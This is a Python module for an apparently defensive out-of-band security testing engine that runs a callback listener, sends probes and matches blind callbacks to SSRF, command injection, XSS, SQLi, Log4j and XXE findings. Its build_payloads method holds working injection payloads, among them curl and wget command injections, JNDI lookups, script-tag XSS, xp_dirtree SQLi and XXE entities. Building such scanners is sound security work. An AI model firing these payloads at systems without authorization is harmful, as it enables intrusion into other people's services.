"""
Hybrid Out-Of-Band Application Security Testing (OAST Engine)
Supports:
1. Built-in Local Asynchronous HTTP/TCP Listener (ideal for air-gapped / local VM testbeds)
2. Custom External OOB Callback URLs (Burp Collaborator, Interactsh, custom webhooks)
Correlates asynchronous blind callbacks to detect:
- OWASP A10:2021 Server-Side Request Forgery (Blind SSRF)
- OWASP A03:2021 OS Command Injection (Blind RCE / Callback Verification)
- OWASP A05:2021 XML External Entity Injection (Blind XXE)
"""

import http.server
import json
import logging
import random
import re
import socket
import string
import threading
import time
import urllib.parse
import urllib.request
from typing import Any, Dict, List, Optional, Tuple

logger = logging.getLogger("ai_asset_discovery.core.oast_engine")


class OASTCallbackHandler(http.server.BaseHTTPRequestHandler):
    """Internal HTTP handler logging all inbound callbacks."""

    def log_message(self, format, *args):
        # Suppress standard logging to keep console clean
        pass

    def do_GET(self):
        self._record_callback("GET")

    def do_POST(self):
        self._record_callback("POST")

    def do_PUT(self):
        self._record_callback("PUT")

    def do_HEAD(self):
        self._record_callback("HEAD")

    def _record_callback(self, method: str):
        content_length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(content_length).decode("utf-8", errors="ignore") if content_length > 0 else ""

        headers_dict = {k: v for k, v in self.headers.items()}
        client_ip = self.client_address[0] if self.client_address else "unknown"

        callback_record = {
            "timestamp": time.time(),
            "method": method,
            "path": self.path,
            "headers": headers_dict,
            "body": body,
            "client_ip": client_ip,
        }

        # Store in server callback log
        if hasattr(self.server, "callback_log"):
            self.server.callback_log.append(callback_record)

        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Connection", "close")
        self.end_headers()
        self.wfile.write(b'{"status": "received"}')


class OASTEngine:
    """
    Hybrid Out-of-Band Testing Engine.
    Coordinates local and external callbacks, generates trackable payload nonces,
    and correlates inbound triggers to confirm blind vulnerabilities.
    """

    def __init__(
        self,
        custom_oast_url: Optional[str] = None,
        local_host: str = "0.0.0.0",
        local_port: int = 8888,
        advertised_host: Optional[str] = None,
        use_collaborator: Optional[bool] = None,
    ):
        self.custom_oast_url = custom_oast_url.rstrip("/") if custom_oast_url else None
        self.local_host = local_host
        self.local_port = local_port
        self.advertised_host = advertised_host or self._detect_lan_ip()
        self.server: Optional[http.server.HTTPServer] = None
        self.server_thread: Optional[threading.Thread] = None
        self.callback_log: List[Dict[str, Any]] = []
        self.active_nonces: Dict[str, Dict[str, Any]] = {}
        self.is_running = False

        # Auto-detect and wire Burp Suite Pro Collaborator via Burp MCP
        self.burp_mcp_client = None
        self.use_collaborator = False
        allow_collab = (use_collaborator is not False) and (not self.custom_oast_url)
        if allow_collab:
            try:
                from services.burp_mcp_client import burp_mcp_client
                if burp_mcp_client.is_available():
                    burp_mcp_client.initialize()
                    self.burp_mcp_client = burp_mcp_client
                    self.use_collaborator = True
                    logger.info("[OAST Engine] Connected to Burp Suite Pro Collaborator via Burp MCP Server!")
            except Exception as e:
                logger.debug(f"[OAST Engine] Burp MCP Collaborator check notice: {e}")

    def _detect_lan_ip(self) -> str:
        """Attempt to detect the primary local IP address routed towards the network."""
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            ip = s.getsockname()[0]
            s.close()
            return ip
        except Exception:
            return "127.0.0.1"

    def start_local_listener(self) -> bool:
        """Start the built-in asynchronous HTTP listener in a background daemon thread."""
        if self.is_running and self.server:
            return True

        try:
            self.server = http.server.HTTPServer((self.local_host, self.local_port), OASTCallbackHandler)
            self.server.callback_log = self.callback_log
            self.server_thread = threading.Thread(target=self.server.serve_forever, daemon=True)
            self.server_thread.start()
            self.is_running = True
            logger.info(f"[OAST Engine] Local listener active on {self.local_host}:{self.local_port} (Advertised: {self.advertised_host}:{self.local_port})")
            return True
        except Exception as exc:
            logger.warning(f"[OAST Engine] Could not bind local listener on port {self.local_port}: {exc}")
            return False

    def stop_local_listener(self):
        """Shutdown the local listener gracefully."""
        if self.server:
            try:
                self.server.shutdown()
                self.server.server_close()
            except Exception:
                pass
            self.server = None
        self.is_running = False

    def get_base_callback_url(self) -> str:
        """Return the effective base callback URL (custom, collaborator, or local listener)."""
        if self.custom_oast_url:
            return self.custom_oast_url
        if self.use_collaborator and self.burp_mcp_client:
            payload = self.burp_mcp_client.generate_collaborator_payload()
            if payload:
                return f"http://{payload}"
        return f"http://{self.advertised_host}:{self.local_port}"

    def generate_token(self, target_url: str, param_name: str, vuln_type: str) -> Tuple[str, str]:
        """
        Generate a unique nonce and full callback URL for a test probe.
        Prioritizes Burp Collaborator when available for internet-facing validation.
        Returns: (nonce, callback_url)
        """
        if self.use_collaborator and self.burp_mcp_client:
            clean_custom = re.sub(r"[^a-zA-Z0-9]", "", f"{vuln_type[:6]}{param_name[:6]}")[:12] or None
            ctx = self.burp_mcp_client.generate_collaborator_context(custom_data=clean_custom)
            if ctx:
                domain = ctx["domain"]
                payload_id = ctx["payload_id"]
                full_callback_url = f"http://{domain}"
                self.active_nonces[payload_id] = {
                    "target_url": target_url,
                    "param_name": param_name,
                    "vuln_type": vuln_type,
                    "created_at": time.time(),
                    "full_callback_url": full_callback_url,
                    "payload_id": payload_id,
                    "domain": domain,
                    "is_collaborator": True,
                }
                return payload_id, full_callback_url

        rand_str = "".join(random.choices(string.ascii_lowercase + string.digits, k=8))
        nonce = f"oast_{vuln_type}_{rand_str}"
        base = self.get_base_callback_url()
        full_callback_url = f"{base}/{nonce}"

        self.active_nonces[nonce] = {
            "target_url": target_url,
            "param_name": param_name,
            "vuln_type": vuln_type,
            "created_at": time.time(),
            "full_callback_url": full_callback_url,
            "is_collaborator": False,
        }
        return nonce, full_callback_url

    def generate_payload(self, vulnerability_type: str = "ssrf", target_domain: str = "target.local") -> Tuple[str, str]:
        """Convenience method for Web UI payload generation."""
        return self.generate_token(target_url=target_domain, param_name="payload", vuln_type=vulnerability_type)

    def build_payloads(self, nonce: str, callback_url: str, vuln_type: str) -> List[str]:
        """Generate targeted blind payloads containing the callback URL."""
        parsed = urllib.parse.urlparse(callback_url)
        host_port = parsed.netloc or callback_url.replace("http://", "").replace("https://", "").split("/")[0]

        if vuln_type in ("ssrf", "blind_ssrf"):
            return [
                callback_url,
                f"{callback_url}?ref=ssrf_audit",
                f"http://{host_port}",
                f"https://{host_port}",
            ]
        elif vuln_type in ("cmdi", "rce", "blind_rce"):
            return [
                f"; curl -s {callback_url} #",
                f"| curl -s {callback_url} #",
                f"& curl -s {callback_url} &",
                f"; wget -qO- {callback_url} #",
                f"| wget -qO- {callback_url} #",
                f"; nslookup {host_port} #",
                f"||nslookup {host_port}||",
            ]
        elif vuln_type in ("log4j",):
            return [
                f"${{jndi:ldap://{host_port}/a}}",
                f"${{jndi:rmi://{host_port}/a}}",
                f"${{jndi:dns://{host_port}/a}}",
            ]
        elif vuln_type in ("xss", "blind_xss"):
            return [
                f"\"><script src=\"{callback_url}\"></script>",
                f"\" autofocus onfocus=\"fetch('{callback_url}')\">",
                f"<img src=\"{callback_url}\">",
            ]
        elif vuln_type in ("sqli", "blind_sqli"):
            return [
                f"'; SELECT LOAD_FILE(CONCAT('\\\\\\\\',{host_port},'\\\\a'));--",
                f"'; EXEC master..xp_dirtree '//{host_port}/a';--",
            ]
        elif vuln_type in ("xxe", "blind_xxe"):
            return [
                f'<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % ext SYSTEM "{callback_url}"> %ext;]><root>&ext;</root>',
                f'<!DOCTYPE test [<!ENTITY test SYSTEM "{callback_url}">]><test>&test;</test>',
            ]
        return [callback_url]

    @staticmethod
    def _get_vuln_metadata(vuln_type: str, param_name: str) -> Tuple[str, str, float, str, str, str, str]:
        v_low = vuln_type.lower()
        if "ssrf" in v_low:
            name = f"OWASP A10: Blind Server-Side Request Forgery (SSRF) on '{param_name}'"
            sev = "HIGH"
            cvss = 8.6
            cve = "CWE-918"
            desc = f"Target server triggered an out-of-band HTTP request to callback URL when injecting parameter '{param_name}'."
            impact = "Server can be coerced into reaching internal microservices, cloud metadata services, or external unauthorized hosts."
            rem = "Enforce strict destination allowlists and disable following arbitrary outbound URLs provided by clients."
        elif "cmd" in v_low or "rce" in v_low or "log4j" in v_low:
            name = f"OWASP A03: Blind OS Command Injection (RCE) on '{param_name}'"
            sev = "CRITICAL"
            cvss = 9.8
            cve = "CWE-78"
            desc = f"Target server executed injected system commands resulting in an out-of-band network callback via '{param_name}'."
            impact = "Complete operating system compromise via unauthenticated remote code execution."
            rem = "Never pass user-supplied input directly to system shells. Use parameterized process APIs."
        elif "xss" in v_low:
            name = f"OWASP A03: Blind Cross-Site Scripting (XSS) on '{param_name}'"
            sev = "HIGH"
            cvss = 7.5
            cve = "CWE-79"
            desc = f"Target application triggered an asynchronous browser request to callback URL via '{param_name}'."
            impact = "Execution of arbitrary JavaScript in the context of administrative or victim user sessions."
            rem = "Contextually encode all user-supplied data and implement Content Security Policy (CSP)."
        elif "sql" in v_low:
            name = f"OWASP A03: Out-Of-Band SQL Injection (OOB SQLi) on '{param_name}'"
            sev = "CRITICAL"
            cvss = 9.8
            cve = "CWE-89"
            desc = f"Target database executed out-of-band network interaction function via parameter '{param_name}'."
            impact = "Complete backend database compromise and potential server access."
            rem = "Use parameterized SQL statements and prepared queries."
        else:
            name = f"OWASP A05: Out-Of-Band XML External Entity Injection (XXE) on '{param_name}'"
            sev = "HIGH"
            cvss = 8.2
            cve = "CWE-611"
            desc = f"Target server parsed an external XML entity resulting in an out-of-band network callback via '{param_name}'."
            impact = "Unauthorized external HTTP/DNS calls and potential internal file exfiltration."
            rem = "Disable external DTD resolution and XML external entity processing in XML parsers."
        return name, sev, cvss, cve, desc, impact, rem

    def poll_callbacks(self, wait_seconds: float = 2.5) -> List[Dict[str, Any]]:
        """
        Poll callback log to correlate received hits with active nonces.
        Checks both local HTTP listener logs and Burp Collaborator interactions.
        Returns validated vulnerability findings for all triggered nonces.
        """
        if wait_seconds > 0:
            time.sleep(wait_seconds)

        confirmed_findings: List[Dict[str, Any]] = []

        # 1. Check local listener callback log
        for record in list(self.callback_log):
            req_path = record.get("path", "")
            for nonce, meta in list(self.active_nonces.items()):
                if not meta.get("is_collaborator") and nonce in req_path:
                    vuln_type = meta["vuln_type"]
                    target_url = meta["target_url"]
                    param_name = meta["param_name"]
                    client_ip = record.get("client_ip", "remote_target")

                    name, sev, cvss, cve, desc, impact, rem = self._get_vuln_metadata(vuln_type, param_name)
                    finding = {
                        "name": name,
                        "template_id": f"oast_{vuln_type}",
                        "severity": sev,
                        "matched_at": target_url,
                        "cve_ids": [cve],
                        "description": desc,
                        "raw": {
                            "template-id": f"oast_{vuln_type}",
                            "info": {
                                "name": name,
                                "severity": sev.lower(),
                                "description": desc,
                                "impact": impact,
                                "remediation": rem,
                                "classification": {
                                    "cvss-score": cvss,
                                    "cwe-id": [cve],
                                },
                            },
                            "matched-at": target_url,
                            "curl-command": f"# Out-Of-Band Trigger Verified\n# Injected Nonce: {nonce}\n# Inbound Trigger from Client IP: {client_ip} at {record.get('timestamp')}",
                            "request": f"Injected parameter: {param_name} -> {meta.get('full_callback_url')}",
                            "response": f"HTTP Callback Received:\nMethod: {record.get('method')}\nPath: {req_path}\nFrom IP: {client_ip}\nHeaders: {json.dumps(record.get('headers'), indent=2)}",
                        },
                    }
                    confirmed_findings.append(finding)
                    self.active_nonces.pop(nonce, None)

        # 2. Check Burp Collaborator interactions if active
        if self.use_collaborator and self.burp_mcp_client:
            collab_nonces = {k: v for k, v in self.active_nonces.items() if v.get("is_collaborator")}
            if collab_nonces:
                try:
                    # Batch poll all interactions across the collaborator session
                    all_interactions = self.burp_mcp_client.get_collaborator_interactions()
                    # Group interactions by matching payload_id or domain
                    matched_interactions: Dict[str, List[Dict[str, Any]]] = {}
                    for ix in all_interactions:
                        ix_id = ix.get("id") or ix.get("payloadId") or ix.get("payload_id")
                        ix_raw = str(ix)
                        matched = False
                        if ix_id and ix_id in collab_nonces:
                            matched_interactions.setdefault(ix_id, []).append(ix)
                            matched = True
                        if not matched:
                            for n_id, n_meta in collab_nonces.items():
                                if (n_meta.get("domain") and n_meta["domain"] in ix_raw) or (n_id in ix_raw):
                                    matched_interactions.setdefault(n_id, []).append(ix)
                                    matched = True
                                    break

                    for nonce, meta in list(collab_nonces.items()):
                        ix_list = matched_interactions.get(nonce, [])
                        if not ix_list:
                            p_id = meta.get("payload_id", nonce)
                            try:
                                single_ix = self.burp_mcp_client.get_collaborator_interactions(p_id)
                                if single_ix:
                                    ix_list = single_ix
                            except Exception:
                                pass

                        if ix_list:
                            vuln_type = meta["vuln_type"]
                            target_url = meta["target_url"]
                            param_name = meta["param_name"]
                            interaction_desc = []
                            for ix in ix_list:
                                proto = ix.get("type") or ix.get("protocol") or "DNS/HTTP"
                                c_ip = ix.get("clientIp") or ix.get("client_ip") or ix.get("source") or ix.get("client") or "remote_target"
                                interaction_desc.append(f"Protocol: {proto} from {c_ip} at {ix.get('time') or ix.get('timestamp') or time.time()}")

                            name, sev, cvss, cve, desc, impact, rem = self._get_vuln_metadata(vuln_type, param_name)
                            finding = {
                                "name": name,
                                "template_id": f"oast_{vuln_type}",
                                "severity": sev,
                                "matched_at": target_url,
                                "cve_ids": [cve],
                                "description": desc,
                                "raw": {
                                    "template-id": f"oast_{vuln_type}",
                                    "info": {
                                        "name": name,
                                        "severity": sev.lower(),
                                        "description": desc,
                                        "impact": impact,
                                        "remediation": rem,
                                        "classification": {
                                            "cvss-score": cvss,
                                            "cwe-id": [cve],
                                        },
                                    },
                                    "matched-at": target_url,
                                    "curl-command": f"# Out-Of-Band Burp Collaborator Interaction Verified\n# Collaborator Payload ID: {meta.get('payload_id')}\n# Domain: {meta.get('domain')}",
                                    "request": f"Injected parameter: {param_name} -> {meta.get('full_callback_url')}",
                                    "response": "Burp Collaborator Interactions:\n" + "\n".join(interaction_desc or [json.dumps(ix_list, indent=2)]),
                                },
                            }
                            confirmed_findings.append(finding)
                            self.active_nonces.pop(nonce, None)
                except Exception as c_err:
                    logger.debug(f"[OAST Engine] Error polling collaborator: {c_err}")

        return confirmed_findings

